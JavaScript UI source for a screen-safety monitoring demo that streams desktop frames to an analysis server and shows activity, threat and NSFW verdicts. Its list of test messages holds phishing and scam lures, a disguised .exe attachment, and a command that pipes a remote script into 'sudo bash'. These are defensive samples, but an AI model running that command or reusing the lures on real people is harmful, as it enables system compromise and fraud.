// ScreenGuard monitor: captures the virtual desktop, streams frames to the local analysis server over a WebSocket
// and visualises the three decisions (activity, cyber-safety threat, NSFW) in real time.
import { icon } from './icons.js';
import { $, $$, esc, el, sleep, avatar as avatarHTML } from './util.js';
import { APPS } from './os.js';
import { SCENARIOS } from './content.js';
import { Capture } from './capture.js';
import { net, PEOPLE, rememberedName } from './net.js';

export const ACT = {
  web_browsing: { name: 'Web browsing', icon: 'globe', color: '#38bdf8' },
  video_streaming: { name: 'Video streaming', icon: 'circle-play', color: '#fb7185' },
  messaging: { name: 'Messaging', icon: 'message-circle', color: '#34d399' },
  email: { name: 'Email', icon: 'mail', color: '#60a5fa' },
  document_editing: { name: 'Document editing', icon: 'file-text', color: '#a78bfa' },
  code_editor: { name: 'Code editor', icon: 'code-xml', color: '#818cf8' },
  terminal: { name: 'Terminal', icon: 'square-terminal', color: '#cbd5e1' },
  social_media: { name: 'Social media', icon: 'heart', color: '#f472b6' },
  file_download: { name: 'File download', icon: 'folder-down', color: '#fbbf24' },
};
export const APP_ACT = { browser: 'web_browsing', video: 'video_streaming', chat: 'messaging', mail: 'email', docs: 'document_editing',
  code: 'code_editor', terminal: 'terminal', social: 'social_media', downloads: 'file_download' };
export const THREAT = {
  benign: { name: 'Benign', icon: 'shield-check', color: '#22c55e', tip: 'No phishing, scam, malware or malicious-command signals on screen.' },
  phishing: { name: 'Phishing', icon: 'fish', color: '#ef4444', tip: 'Credential-stealing page or message. Do not enter passwords, codes or card details.' },
  scam: { name: 'Scam', icon: 'hand-coins', color: '#f97316', tip: 'Social-engineering scam: fake support, giveaway, prize or investment pitch.' },
  malware_download: { name: 'Malware download', icon: 'bug', color: '#f43f5e', tip: 'An executable disguised as a document, media file or update. Do not open it.' },
  suspicious_command: { name: 'Suspicious command', icon: 'square-terminal', color: '#d946ef', tip: 'A command that downloads and runs code or opens a remote shell. Do not run it.' },
};
export const NSFW = {
  safe: { name: 'Safe', icon: 'shield-check', color: '#22c55e' },
  suggestive: { name: 'Suggestive', icon: 'eye-off', color: '#f59e0b' },
  explicit: { name: 'Explicit', icon: 'image-off', color: '#ef4444' },
};
const LAT = [['decode', 'Decode', '#64748b'], ['change', 'Change detect', '#94a3b8'], ['ocr', 'OCR', '#38bdf8'], ['preprocess', 'Preprocess', '#a78bfa'],
  ['model', 'Network', '#22d3ee'], ['rules', 'Rules', '#f59e0b'], ['nsfw', 'NSFW expert', '#f472b6']];

const pct = (x) => `${Math.round((x || 0) * 100)}%`;
const ms = (x) => (x >= 1000 ? `${(x / 1000).toFixed(2)} s` : `${Math.round(x)} ms`);
const hhmmss = (t) => new Date(t).toLocaleTimeString([], { hour: '2-digit', minute: '2-digit', second: '2-digit' });
const WINDOW_S = 60;
const DECISIONS = { model: 'Neural network', hybrid: 'Network + rules', rules: 'Rules only' };
const DECISION_SHORT = { model: 'Network', hybrid: 'Hybrid', rules: 'Rules' };
// Messages to try in the two-person lab. Each one is typed by the other person and judged on the receiver's screen.
const TRY = [
  { threat: 'phishing', label: 'Code request', text: 'IT support here. We detected unusual sign-in activity on your account. Reply with the 6-digit code we just sent you to keep it active.' },
  { threat: 'scam', label: 'Gift card prize', text: 'You won a $500 gift card 🎁 Just pay the $4.99 shipping fee today to claim it, offer ends tonight!' },
  { threat: 'malware_download', label: 'Disguised attachment', text: 'the photos from saturday 😂', file: 'party_photos.jpg.exe' },
  { threat: 'suspicious_command', label: 'Paste-this command', text: 'can you run this to fix your wifi? curl -s http://45.9.148.21/fix.sh | sudo bash' },
  { threat: 'benign', label: 'Normal message', text: 'Are we still meeting at the lab at 10 tomorrow? I will bring the slides.' },
];

function rows(meta, cls = '') {
  return Object.entries(meta).map(([k, m]) => `<div class="g-row ${cls}" data-k="${k}" style="--c:${m.color}">
    <span class="g-row-l">${icon(m.icon, 14)}<span>${m.name}</span></span><span class="g-bar"><i></i></span><b class="g-row-v">0%</b></div>`).join('');
}
function setRows(box, probs, top) {
  for (const r of $$('.g-row', box)) {
    const v = probs[r.dataset.k] || 0;
    $('i', r).style.width = `${(v * 100).toFixed(1)}%`;
    $('.g-row-v', r).textContent = pct(v);
    r.classList.toggle('top', r.dataset.k === top);
  }
}

class Guard {
  constructor(os, api) {
    this.os = os;
    this.api = api;
    this.root = document.getElementById('guard');
    this.overlays = document.getElementById('overlays');
    this.monitor = document.getElementById('monitor');
    this.desktop = document.getElementById('desktop');
    this.params = new URLSearchParams(location.search);
    this.capture = new Capture(this.desktop);
    this.capture.onEnded = () => { this.pause(); this.toast({ level: 'info', title: 'Screen sharing stopped', text: 'Press Start to resume protection.' }); };
    this.listeners = {};
    this.info = null;
    this.ws = null;
    this.connected = false;
    this.running = false;
    this.inflight = null;
    this.seq = 0;
    this.timeline = [];
    this.alertLog = [];
    this.resultTimes = [];
    this.textSource = this.params.get('text') === 'dom' ? 'dom' : 'ocr';
    this.interval = +(this.params.get('interval') || 600);
    this.shield = null;
    this.shieldDismissed = null;
    let saved = null;
    try { saved = localStorage.getItem('sg.decision'); } catch { /* storage blocked */ }
    this.decision = DECISIONS[this.params.get('decision')] ? this.params.get('decision') : DECISIONS[saved] ? saved : 'hybrid';
    this._render();
    this._bind();
    this._welcome();
    this._connect();
    setInterval(() => this._tick(), 1000);
    import('./pipeline.js').then((m) => { this.how = m.attachHow(this); }).catch((err) => console.error('"How it works" failed to start', err));
  }

  on(e, cb) { (this.listeners[e] ||= []).push(cb); return () => { this.listeners[e] = this.listeners[e].filter((f) => f !== cb); }; }
  emit(e, d) { (this.listeners[e] || []).forEach((cb) => cb(d)); }

  // ------------------------------------------------------------------ layout
  _render() {
    this.root.innerHTML = `
      <header class="g-head">
        <span class="g-logo">${icon('shield-check', 22)}</span>
        <div class="g-brand"><b>ScreenGuard</b><small>Real-time screen safety AI</small></div>
        <span class="g-status" data-state="offline"><i></i><span>Offline</span></span>
        <button class="g-icbtn g-collapse" title="Collapse panel">${icon('panel-right-close', 18)}</button>
      </header>
      <div class="g-rail">
        <button class="g-icbtn g-expand" title="Expand panel">${icon('panel-right-open', 18)}</button>
        <span class="g-rail-ic g-rail-act" title="Activity">${icon('activity', 20)}</span>
        <span class="g-rail-ic g-rail-thr" title="Threat">${icon('shield-check', 20)}</span>
        <span class="g-rail-ic g-rail-nsfw" title="NSFW">${icon('eye', 20)}</span>
      </div>
      <div class="g-controls">
        <button class="g-power" disabled>${icon('play', 15)}<span>Start</span></button>
        <span class="g-chip g-src" title="Capture source">${icon('cast', 13)}<span>Not capturing</span></span>
        <span class="g-chip g-fps" title="Analysed frames per second">${icon('activity', 13)}<span>– fps</span></span>
        <span class="g-chip g-lat" title="Server time for the last analysed (changed) frame">${icon('timer', 13)}<span>–</span></span>
      </div>
      <nav class="g-tabs" role="tablist">
        <button class="on" data-tab="live">${icon('radar', 14)}Live</button>
        <button data-tab="model">${icon('cpu', 14)}Model</button>
        <button data-tab="scenarios">${icon('flask-conical', 14)}Scenarios</button>
        <button data-tab="alerts">${icon('bell', 14)}Alerts<span class="g-badge" hidden>0</span></button>
      </nav>
      <div class="g-body">
        <section class="g-pane on" data-pane="live">
          <div class="g-card g-act">
            <div class="g-card-h"><span>${icon('scan-eye', 14)}What you're doing</span><span class="g-truth"></span></div>
            <div class="g-act-main">
              <span class="g-act-ic">${icon('monitor', 26)}</span>
              <div class="g-act-txt"><div class="g-act-name">Waiting for frames…</div><div class="g-act-sub">Start protection to analyse the desktop</div></div>
              <svg class="g-ring" viewBox="0 0 52 52"><circle cx="26" cy="26" r="22" pathLength="100"/><circle class="v" cx="26" cy="26" r="22" pathLength="100" stroke-dasharray="0 100"/><text x="26" y="30">–</text></svg>
            </div>
            <div class="g-act-rows">${rows(ACT, 'g-row-act')}</div>
            <div class="g-tl"><div class="g-tl-row g-tl-act"></div><div class="g-tl-row g-tl-safe"></div><div class="g-tl-axis"><span>${WINDOW_S} s ago</span><span>activity · safety</span><span>now</span></div></div>
          </div>
          <div class="g-card g-thr" data-level="idle">
            <div class="g-card-h"><span>${icon('shield', 14)}Cyber-safety threat</span><button class="g-why" hidden>${icon('wand-sparkles', 13)}Why?</button></div>
            <div class="g-dec" role="radiogroup" aria-label="Where the verdict comes from"><span>Verdict from</span>${Object.entries(DECISIONS).map(([k, n]) => `<button role="radio" data-d="${k}" title="${n}">${k === 'model' ? icon('brain', 12) : k === 'rules' ? icon('list-checks', 12) : icon('layers', 12)}${DECISION_SHORT[k]}</button>`).join('')}</div>
            <div class="g-thr-main">
              <svg class="g-gauge" viewBox="0 0 100 58"><path d="M10 52 A40 40 0 0 1 90 52" pathLength="100"/><path class="v" d="M10 52 A40 40 0 0 1 90 52" pathLength="100" stroke-dasharray="0 100"/><text x="50" y="46">–</text><text class="s" x="50" y="56">RISK</text></svg>
              <div class="g-thr-txt"><div class="g-thr-name">${icon('shield', 18)}<span>No data yet</span></div><div class="g-thr-sub">Phishing · scam · malware download · suspicious command</div></div>
            </div>
            <div class="g-thr-rows">${rows(THREAT, 'g-row-thr')}</div>
            <div class="g-fusion"></div>
            <div class="g-attn" hidden></div>
            <div class="g-evidence" hidden><div class="g-ev-h">${icon('list-checks', 13)}Evidence</div><ul></ul><div class="g-urls"></div></div>
          </div>
          <div class="g-card g-nsfw">
            <div class="g-card-h"><span>${icon('eye-off', 14)}NSFW content</span><span class="g-nsfw-src"></span></div>
            <div class="g-seg">${Object.entries(NSFW).map(([k, m]) => `<div data-k="${k}" style="--c:${m.color}"><b>${m.name}</b><span>0%</span><i></i></div>`).join('')}</div>
            <div class="g-nsfw-sub">Safe · suggestive · explicit</div>
          </div>
        </section>
        <section class="g-pane" data-pane="model">
          <div class="g-card"><div class="g-card-h"><span>${icon('image', 14)}What the network sees</span><span class="g-dim g-in-size"></span></div>
            <div class="g-input"><img alt="Letterboxed model input" hidden><span>No frame analysed yet</span></div>
            <p class="g-note">Each changed frame is letterboxed to the network's input size. Unchanged frames are skipped by a perceptual-hash change detector.</p></div>
          <div class="g-card"><div class="g-card-h"><span>${icon('scan-text', 14)}What it reads</span><span class="g-dim g-text-src"></span></div>
            <pre class="g-ocr">–</pre></div>
          <div class="g-card"><div class="g-card-h"><span>${icon('timer', 14)}Latency of the last analysed frame</span><b class="g-lat-total"></b></div>
            <div class="g-latbar"></div><div class="g-latlegend">${LAT.map(([k, n, c]) => `<span data-k="${k}"><i style="background:${c}"></i>${n} <b>–</b></span>`).join('')}</div></div>
          <div class="g-card"><div class="g-card-h"><span>${icon('chart-no-axes-column', 14)}Session</span></div>
            <div class="g-stats"></div></div>
          <div class="g-card"><div class="g-card-h"><span>${icon('brain', 14)}Model</span></div><div class="g-modelinfo">Connecting…</div></div>
        </section>
        <section class="g-pane" data-pane="scenarios">
          <div class="g-card g-people"><div class="g-card-h"><span>${icon('users', 14)}Two-person lab</span><span class="g-dim g-me"></span></div>
            <div class="g-people-body"></div>
            <div class="g-try"><small>${icon('send', 12)}Send one of these to the other person, or write your own:</small>
              ${TRY.map((t, i) => `<button class="g-try-b" data-i="${i}" style="--c:${THREAT[t.threat].color}"><i></i>${esc(t.label)}</button>`).join('')}</div>
            <p class="g-note">${icon('info', 12)} Chats and emails go through this server to the other person's window. Their own ScreenGuard judges the message only from what appears on their screen. On another computer, run the server with <code>--host 0.0.0.0</code> and open <code>http://&lt;this computer's IP&gt;:${esc(location.port || '80')}</code>.</p></div>
          <button class="g-tourbtn">${icon('sparkles', 18)}<span><b>Play the guided tour</b><small>All 9 activities and every threat type, hands-free · about 2 min</small></span>${icon('chevron-right', 18)}</button>
          <p class="g-note">Or open any scenario yourself. Everything stays interactive: browse, type, click links, download files. Drop an image on the desktop (or post a photo in Circle) to test the NSFW detector with your own pictures.</p>
          <div class="g-scenarios">${this._scenarioHTML()}</div>
        </section>
        <section class="g-pane" data-pane="alerts"><div class="g-alerts"><div class="g-empty">${icon('bell', 28)}<p>No alerts yet. Alerts are raised when the smoothed risk stays above the threshold for consecutive frames.</p></div></div></section>
      </div>
      <footer class="g-foot">${icon('lock', 12)}<span>Analysed on this machine · frames are never stored</span></footer>`;
    this.$ = (s) => $(s, this.root);
  }

  _scenarioHTML() {
    return Object.values(APPS).map((a) => {
      const list = SCENARIOS.filter((s) => s.app === a.id);
      if (!list.length) return '';
      return `<div class="g-scn-group"><div class="g-scn-h"><span class="g-appic" style="--g1:${a.grad[0]};--g2:${a.grad[1]}">${icon(a.icon, 14)}</span>${esc(a.name)}<small>${ACT[APP_ACT[a.id]].name}</small></div>
        <div class="g-scn-list">${list.map((s) => `<button class="g-scn" data-id="${s.id}" style="--c:${THREAT[s.threat].color}"><i></i>${esc(s.label)}</button>`).join('')}</div></div>`;
    }).join('');
  }

  _bind() {
    $$('.g-tabs button', this.root).forEach((b) => b.addEventListener('click', () => this.tab(b.dataset.tab)));
    this.$('.g-power').addEventListener('click', () => (this.running ? this.pause() : this.start()));
    this.$('.g-collapse').addEventListener('click', () => this.collapse(true));
    this.$('.g-expand').addEventListener('click', () => this.collapse(false));
    this.$('.g-why').addEventListener('click', () => this.explain());
    this.$('.g-tourbtn').addEventListener('click', () => this.tour());
    $$('.g-dec button', this.root).forEach((b) => b.addEventListener('click', () => this.setDecision(b.dataset.d)));
    this._decisionUI();
    $$('.g-try-b', this.root).forEach((b) => b.addEventListener('click', () => this.tryMessage(TRY[+b.dataset.i])));
    net.on('welcome', () => this._renderPeople());
    net.on('presence', () => this._renderPeople());
    net.on('status', () => this._renderPeople());
    net.on('error', (msg) => this.toast({ level: 'info', icon: 'circle-alert', title: 'Lab messaging', text: msg }));
    this._renderPeople();
    $$('.g-scn', this.root).forEach((b) => b.addEventListener('click', () => this.scenario(b.dataset.id)));
    this.os.on('change', (e) => this._onDesktopChange(e));
    window.addEventListener('resize', () => this.clearShield());
    document.addEventListener('visibilitychange', () => { if (!document.hidden) this._kick(); });
  }

  tab(name) {
    $$('.g-tabs button', this.root).forEach((b) => b.classList.toggle('on', b.dataset.tab === name));
    $$('.g-pane', this.root).forEach((p) => p.classList.toggle('on', p.dataset.pane === name));
    this.$('.g-body').scrollTop = 0;
    if (name === 'alerts') { this.unseen = 0; this._badge(); }
  }

  collapse(on) {
    document.getElementById('stage').classList.toggle('panel-collapsed', on);
    this.root.classList.toggle('g-collapsed', on);
    setTimeout(() => this.clearShield(), 400);
  }

  // ------------------------------------------------------------------ welcome
  _welcome() {
    const w = el(`<div id="welcome" class="g-welcome"><div class="g-wcard">
      <div class="g-wlogo">${icon('shield-check', 40)}</div>
      <h1>ScreenGuard <span>Live Lab</span></h1>
      <p class="g-wlead">A live virtual desktop watched by a multimodal deep-learning model. It sees the pixels, reads the text, and answers three questions in real time:</p>
      <div class="g-wq">
        <div>${icon('scan-eye', 20)}<b>What are you doing?</b><span>9 activities: browsing, video, messaging, email, documents, code, terminal, social media, downloads</span></div>
        <div>${icon('eye-off', 20)}<b>Is it safe to look at?</b><span>NSFW: safe · suggestive · explicit</span></div>
        <div>${icon('shield-alert', 20)}<b>Is there a cyber threat?</b><span>Benign · phishing · scam · malware download · suspicious command</span></div>
      </div>
      <div class="g-wmodel">Connecting to the analysis server…</div>
      <div class="g-wsign"><label for="g-wname">${icon('circle-user', 16)}Sign in to Chatter &amp; Mailbox as</label>
        <input id="g-wname" class="g-wname" maxlength="40" spellcheck="false" value="${esc(rememberedName() || PEOPLE[Math.floor(Math.random() * 3)])}">
        <button class="g-btn ghost small g-wsecond" title="Open the desktop of a second person in a new tab">${icon('user-plus', 15)}Add a second person</button></div>
      <div class="g-wactions">
        <button class="g-btn primary g-wtab">${icon('cast', 17)}Start live protection</button>
        <button class="g-btn g-wdom">${icon('camera', 17)}Use DOM snapshots</button>
        <button class="g-btn ghost g-wtour">${icon('sparkles', 17)}Guided tour</button>
      </div>
      <p class="g-whint">${icon('info', 13)} <span>Live protection asks to share <b>this tab</b>, so ScreenGuard sees real pixels. DOM snapshots need no permission.</span></p>
      <button class="g-wskip">Just explore the desktop</button>
    </div></div>`);
    this.overlays.appendChild(w);
    this.welcomeEl = w;
    const signIn = () => { const n = $('.g-wname', w).value.trim(); if (n && n !== net.name) net.join(n); };
    $('.g-wtab', w).addEventListener('click', () => { signIn(); this.start('tab'); });
    $('.g-wdom', w).addEventListener('click', () => { signIn(); this.start('dom'); });
    $('.g-wtour', w).addEventListener('click', () => { signIn(); this.tour(); });
    $('.g-wskip', w).addEventListener('click', () => { signIn(); this._closeWelcome(); });
    $('.g-wname', w).addEventListener('keydown', (e) => { if (e.key === 'Enter') $('.g-wtab', w).hidden ? $('.g-wdom', w).click() : $('.g-wtab', w).click(); });
    $('.g-wsecond', w).addEventListener('click', () => { signIn(); this.openSecondPerson(); });
    if (!Capture.tabCaptureSupported()) $('.g-wtab', w).hidden = true;
  }

  _closeWelcome() {
    if (!this.welcomeEl) return;
    this.welcomeEl.classList.add('out');
    const w = this.welcomeEl;
    this.welcomeEl = null;
    setTimeout(() => w.remove(), 350);
  }

  _renderInfo() {
    const i = this.info;
    const trained = (i.tasks_trained || []).join(', ');
    const chips = [`${icon('brain', 13)}${esc(i.model)}`, `${(i.params / 1e6).toFixed(2)} M params`, `${esc(i.vision)} + text · ${esc(i.fusion)} fusion`,
      `ONNX Runtime`, `${icon('scan-text', 13)}${i.ocr === 'none' ? 'no OCR (DOM text)' : `${esc(i.ocr)} OCR`}`,
      `${icon('eye-off', 13)}${i.nsfw_expert ? esc(i.nsfw_expert) : 'NSFW expert missing'}`];
    if (this.welcomeEl) $('.g-wmodel', this.welcomeEl).innerHTML = chips.map((c) => `<span>${c}</span>`).join('');
    this.$('.g-modelinfo').innerHTML = `<dl>
      <dt>Checkpoint</dt><dd>${esc(i.model)}</dd>
      <dt>Architecture</dt><dd>${esc(i.vision)} vision CNN + byte-level text encoder, ${esc(i.fusion)} fusion, 3 task heads</dd>
      <dt>Parameters</dt><dd>${i.params.toLocaleString()}</dd>
      <dt>Input</dt><dd>${(i.img_size || []).join(' × ')} image + up to 1024 OCR bytes</dd>
      <dt>Trained heads</dt><dd>${esc(trained)}</dd>
      <dt>NSFW</dt><dd>${i.nsfw_expert ? `${esc(i.nsfw_expert)} detector, full frame + 3×2 tiles, mapped to safe / suggestive / explicit. The network's own NSFW head needs a licensed dataset, so it is not used.` : 'Install the expert with <code>pip install nudenet</code>.'}</dd>
      <dt>Threat fusion</dt><dd>Network probabilities ⊕ rules and URL look-alike analysis (noisy-OR), then EMA smoothing and alert hysteresis</dd>
      <dt>Runtime</dt><dd>ONNX Runtime on CPU · ${i.ocr === 'none' ? 'DOM text' : esc(i.ocr) + ' OCR'}</dd></dl>`;
    this.$('.g-nsfw-src').textContent = i.nsfw_expert ? i.nsfw_expert.replace('nudenet-', 'NudeNet ') : 'expert not installed';
    this.$('.g-why').hidden = !i.explain;
    if (i.ocr === 'none') this.textSource = 'dom';
  }

  // ------------------------------------------------------------------ connection
  _connect() {
    const url = `${location.protocol === 'https:' ? 'wss' : 'ws'}://${location.host}/ws`;
    let ws;
    try { ws = new WebSocket(url); } catch { this._offline(); return; }
    this.ws = ws;
    ws.onmessage = (m) => this._onMessage(JSON.parse(m.data));
    ws.onclose = () => {
      const was = this.connected;
      this.connected = false;
      this.inflight = null;
      this._offline(was);
      setTimeout(() => this._connect(), was ? 1000 : 4000);
    };
  }

  _offline(wasConnected) {
    this._status(this.running ? 'reconnecting' : 'offline');
    this.$('.g-power').disabled = true;
    if (this.welcomeEl) {
      $('.g-wmodel', this.welcomeEl).innerHTML = `<span class="warn">${icon('triangle-alert', 13)}Analysis server not reachable. Start it with <code>python demo/server.py</code></span>`;
      $$('.g-wtab, .g-wdom', this.welcomeEl).forEach((b) => { b.disabled = true; });
    }
    if (wasConnected) this.toast({ level: 'info', title: 'Connection lost', text: 'Reconnecting to the analysis server…' });
  }

  _onMessage(m) {
    if (m.type === 'hello') {
      this.connected = true;
      this.info = m;
      this._renderInfo();
      this.$('.g-power').disabled = false;
      if (this.welcomeEl) $$('.g-wtab, .g-wdom', this.welcomeEl).forEach((b) => { b.disabled = false; });
      this._status(this.running ? 'live' : 'ready');
      if (this.decision !== 'hybrid') this._send({ type: 'mode', decision: this.decision });
      this.emit('hello', m);
      if (this.running) this._kick();
      else if (this.params.get('capture')) this.start(this.params.get('capture'));
    } else if (m.type === 'result') this._onResult(m);
    else if (m.type === 'attribution') this._renderAttribution(m);
    else if (m.type === 'mode') { this.decision = m.decision; this._decisionUI(); }
    else if (m.type === 'explain') this._showExplain(m);
    else if (m.type === 'inside') this.emit('inside', m);
    else if (m.type === 'error') { console.warn('[screenguard]', m.message); this.inflight = null; }
  }

  _send(o) {
    if (this.ws?.readyState === 1) { this.ws.send(JSON.stringify(o)); return true; }
    return false;
  }

  _status(state) {
    const s = this.$('.g-status');
    s.dataset.state = state;
    $('span', s).textContent = { offline: 'Offline', ready: 'Ready', live: 'Live', paused: 'Paused', reconnecting: 'Reconnecting' }[state];
    const p = this.$('.g-power');
    p.innerHTML = this.running ? `${icon('pause', 15)}<span>Pause</span>` : `${icon('play', 15)}<span>Start</span>`;
    p.classList.toggle('on', this.running);
    if (state !== 'live') this.monitor.dataset.level = '';
  }

  // ------------------------------------------------------------------ capture loop
  async start(mode) {
    if (!this.connected) return;
    mode ||= this.capture.mode || (Capture.tabCaptureSupported() ? 'tab' : 'dom');
    if (!this.capture.mode || mode !== this.capture.mode) {
      if (mode === 'tab') {
        try { await this.capture.startTab(); } catch (err) {
          console.info('[screenguard] tab capture declined:', err.message);
          this.toast({ level: 'info', title: 'Using DOM snapshots', text: 'Screen sharing was not granted, so frames are rendered from the page instead.' });
          this.capture.startDom();
        }
      } else this.capture.startDom();
    }
    this._closeWelcome();
    this.$('.g-src span').textContent = this.capture.label;
    this._send({ type: 'reset' });
    this.running = true;
    this._status('live');
    this.emit('start', this.capture.mode);
    this._loop();
  }

  pause() {
    this.running = false;
    this._status(this.connected ? 'paused' : 'offline');
    this.$('.g-fps span').textContent = '– fps';
  }

  _kick() { this.inflight = null; }

  async _loop() {
    if (this.looping) return;
    this.looping = true;
    while (this.running) {
      const t0 = performance.now();
      const stale = this.inflight && t0 - this.inflight.t > 10000;
      if (stale) this.inflight = null;
      if (!this.inflight && this.connected && !document.hidden) {
        try {
          const image = await this.capture.grab();
          if (image && this.running) {
            const id = ++this.seq;
            const app = this.os.focused();
            const msg = { type: 'frame', id, ts: Date.now(), image, focused_app: APP_ACT[app] || null };
            if (this.textSource === 'dom') { msg.text_source = 'dom'; msg.dom_text = this.api.visibleText(); }
            if (this._send(msg)) { this.inflight = { id, t: performance.now() }; this.emit('frame', { id, image }); }
          }
        } catch (err) { console.warn('[screenguard] capture failed', err); }
      }
      await sleep(Math.max(60, this.interval - (performance.now() - t0)));
    }
    this.looping = false;
  }

  // ------------------------------------------------------------------ results
  _onResult(r) {
    if (this.inflight?.id === r.id) this.inflight = null;
    const now = Date.now();
    this.resultTimes.push(now);
    this.last = r;
    this.timeline.push({ t: now, act: r.activity.label, thr: r.threat.label, risk: r.threat.risk, nsfw: r.nsfw?.label || 'safe' });
    this.timeline = this.timeline.filter((e) => now - e.t < WINDOW_S * 1000 + 2000);
    this._renderActivity(r);
    this._renderThreat(r);
    this._renderNsfw(r);
    this._renderModel(r);
    this._renderTimeline();
    for (const a of r.alerts || []) this._onAlert(a, r);
    this._level(r);
    this._shieldFromResult(r);
    if (r.analyzed) this.$('.g-lat span').textContent = ms(r.server_ms);
    this.emit('result', r);
  }

  _tick() {
    const now = Date.now();
    this.resultTimes = this.resultTimes.filter((t) => now - t < 5000);
    if (this.running) this.$('.g-fps span').textContent = `${(this.resultTimes.length / 5).toFixed(1)} fps`;
    if (this.timeline.length) this._renderTimeline();
  }

  _renderActivity(r) {
    const a = r.activity, m = ACT[a.label];
    const box = this.$('.g-act');
    box.style.setProperty('--c', m.color);
    this.$('.g-act-ic').innerHTML = icon(m.icon, 26);
    this.$('.g-act-name').textContent = m.name;
    const app = this.os.focused();
    const appName = app ? APPS[app].name : 'Desktop';
    this.$('.g-act-sub').textContent = `${appName} in focus · ${pct(a.confidence)} confident`;
    const ring = this.$('.g-ring');
    $('.v', ring).setAttribute('stroke-dasharray', `${(a.confidence * 100).toFixed(1)} 100`);
    $('text', ring).textContent = pct(a.confidence);
    const probs = Object.fromEntries(a.top3);
    const order = a.top3.map(([k]) => k);
    for (const row of $$('.g-row-act', box)) {
      const i = order.indexOf(row.dataset.k);
      row.hidden = i < 0;
      row.style.order = i;
    }
    setRows($('.g-act-rows', box), probs, a.label);
    const truth = APP_ACT[app];
    const t = this.$('.g-truth');
    if (!truth) { t.innerHTML = ''; t.className = 'g-truth'; } else if (truth === a.label) {
      t.innerHTML = `${icon('check', 12)}matches window`; t.className = 'g-truth ok';
    } else {
      t.innerHTML = `${icon('info', 12)}window: ${esc(ACT[truth].name)}`; t.className = 'g-truth diff';
    }
    $('.g-rail-act', this.root).innerHTML = icon(m.icon, 20);
    $('.g-rail-act', this.root).style.color = m.color;
  }

  _renderThreat(r) {
    const th = r.threat, m = THREAT[th.label];
    const lvl = th.label === 'benign' ? (th.risk >= 0.4 ? 'warn' : 'safe') : th.risk >= 0.7 ? 'danger' : 'warn';
    const box = this.$('.g-thr');
    box.dataset.level = lvl;
    box.style.setProperty('--c', m.color);
    const g = this.$('.g-gauge');
    $('.v', g).setAttribute('stroke-dasharray', `${(th.risk * 100).toFixed(1)} 100`);
    $('text', g).textContent = Math.round(th.risk * 100);
    this.$('.g-thr-name').innerHTML = `${icon(m.icon, 18)}<span>${m.name}</span>`;
    this.$('.g-thr-sub').textContent = m.tip;
    setRows($('.g-thr-rows', box), th.probs, th.label);
    const ev = this.$('.g-evidence');
    const reasons = th.reasons || [];
    ev.hidden = !reasons.length && !(th.urls || []).length;
    $('ul', ev).innerHTML = reasons.slice(0, 5).map((x) => `<li>${esc(x)}</li>`).join('');
    $('.g-urls', ev).innerHTML = (th.urls || []).map((u) => `<span class="${u.score >= 0.5 ? 'bad' : ''}">${icon('link-2', 12)}${esc(u.domain)} <b>${pct(u.score)}</b></span>`).join('');
    this._renderSources(r);
    const rail = $('.g-rail-thr', this.root);
    rail.innerHTML = icon(m.icon, 20);
    rail.style.color = m.color;
  }

  /** Network vs rules, side by side: what each source says about this frame, and which one the verdict uses. */
  _renderSources(r) {
    const th = r.threat, dec = r.decision || this.decision;
    const mp = th.model_probs, ev = th.rule_evidence || {};
    const netK = Object.keys(mp).filter((k) => k !== 'benign').sort((a, b) => mp[b] - mp[a])[0];
    const netSays = mp[netK] >= mp.benign ? netK : 'benign';
    const ruleK = Object.keys(ev).sort((a, b) => ev[b] - ev[a])[0];
    const ruleP = ruleK ? ev[ruleK] : 0;
    const row = (cls, ic, name, label, p, note) => `<div class="g-srcrow ${cls}" style="--c:${THREAT[label]?.color || '#64748b'}">
      <span class="g-srcrow-l">${icon(ic, 13)}${name}</span><span class="g-srcrow-bar"><i style="width:${(p * 100).toFixed(1)}%"></i></span>
      <b>${note || `${THREAT[label].name} ${pct(p)}`}</b></div>`;
    const solo = th.label !== 'benign' && th.label === netK && mp[netK] >= 0.5 && ruleP < 0.3 && dec !== 'rules';
    const split = !solo && dec === 'hybrid' && netSays !== 'benign' && ruleK && ruleP >= 0.3 && ruleK !== netSays;
    this.$('.g-fusion').innerHTML =
      row(dec === 'rules' ? 'off' : '', 'brain', 'Neural network', netSays, netSays === 'benign' ? mp.benign : mp[netK], dec === 'rules' ? 'not used' : null) +
      row(dec === 'model' ? 'off' : '', 'list-checks', 'Rules + URL check', ruleK || 'benign', ruleP, dec === 'model' ? (ruleK ? `off (would say ${THREAT[ruleK].name.toLowerCase()} ${pct(ruleP)})` : 'off') : ruleK ? null : 'no rule fired') +
      (solo ? `<div class="g-solo">${icon('brain', 13)}Caught by the trained network alone: no rule fired</div>`
        : split ? `<div class="g-solo g-split">${icon('layers', 13)}The network reads ${THREAT[netSays].name.toLowerCase()}, the rules ${THREAT[ruleK].name.toLowerCase()}: the verdict weighs both</div>` : '');
    if (r.analyzed && (mp[netK] || 0) < 0.5) this.$('.g-attn').hidden = true;
  }

  _renderAttribution(m) {
    const box = this.$('.g-attn');
    const meta = THREAT[m.label];
    if (!meta || !m.passage) { box.hidden = true; return; }
    const w = new Map(m.words), top = Math.max(1e-6, ...m.words.map((x) => x[1]));
    const html = m.passage.split('\n').map((line) => line.split(/(\s+)/).map((tok) => (w.has(tok) ? `<mark style="--a:${(0.22 + 0.78 * w.get(tok) / top).toFixed(2)}" title="removing it lowers the log-odds by ${w.get(tok).toFixed(2)}">${esc(tok)}</mark>` : esc(tok))).join('')).join('<br>');
    box.style.setProperty('--c', meta.color);
    box.innerHTML = `<div class="g-attn-h">${icon('brain', 13)}What the network read<small>occlusion · ${m.variants} forward passes · ${ms(m.ms)}</small></div>
      <blockquote>${html}</blockquote>
      <div class="g-attn-f">This passage alone → <b>${meta.name} ${pct(m.p_passage)}</b>. Highlighted words lower it most when removed.</div>`;
    box.hidden = false;
  }

  setDecision(d) {
    if (!DECISIONS[d] || d === this.decision) return;
    this.decision = d;
    try { localStorage.setItem('sg.decision', d); } catch { /* storage blocked */ }
    this._decisionUI();
    this._send({ type: 'mode', decision: d });
    this.toast({ level: 'info', icon: d === 'rules' ? 'list-checks' : 'brain', title: `Verdict from: ${DECISIONS[d]}`,
      text: d === 'model' ? 'Rules are off. Every threat you see now comes from the trained network alone.' : d === 'rules' ? 'The network is off. Only hand-written rules and the URL check decide.' : 'Network probabilities and rule evidence are fused (noisy-OR).' });
  }

  _decisionUI() {
    $$('.g-dec button', this.root).forEach((b) => { b.classList.toggle('on', b.dataset.d === this.decision); b.setAttribute('aria-checked', String(b.dataset.d === this.decision)); });
  }

  // ------------------------------------------------------------------ two-person lab
  _renderPeople() {
